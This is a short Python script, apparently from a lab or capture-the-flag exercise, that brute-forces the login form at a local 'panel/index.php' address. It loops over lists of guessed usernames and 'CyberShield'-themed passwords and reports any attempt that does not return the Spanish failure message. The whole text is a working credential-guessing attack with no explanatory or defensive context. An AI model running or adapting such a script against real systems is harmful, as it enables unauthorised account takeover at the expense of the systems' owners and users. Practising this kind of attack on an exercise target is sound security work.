import requests
url="http://172.17.0.2/panel/index.php"
users=["admin","administrator","root","cyber","cybershield","marcus","elena","jordan","operator","user","test","ftp","ssh","sysadmin","webmaster","info"]
passwords=["admin","password","password123","123456","admin123","cybershield","CyberShield","cyber","toor","root","letmein","welcome","changeme","CyberShield2026","cybershield2026","Shield2026"]
for u in users:
    for p in passwords:
        s=requests.Session()
        r=s.post(url,data={"username":u,"password":p},allow_redirects=False,timeout=5)
        if r.status_code!=200 or "Credenciales incorrectas" not in r.text:
            print("HIT",u,p,r.status_code,len(r.content),r.headers.get("Location"))
print("done")
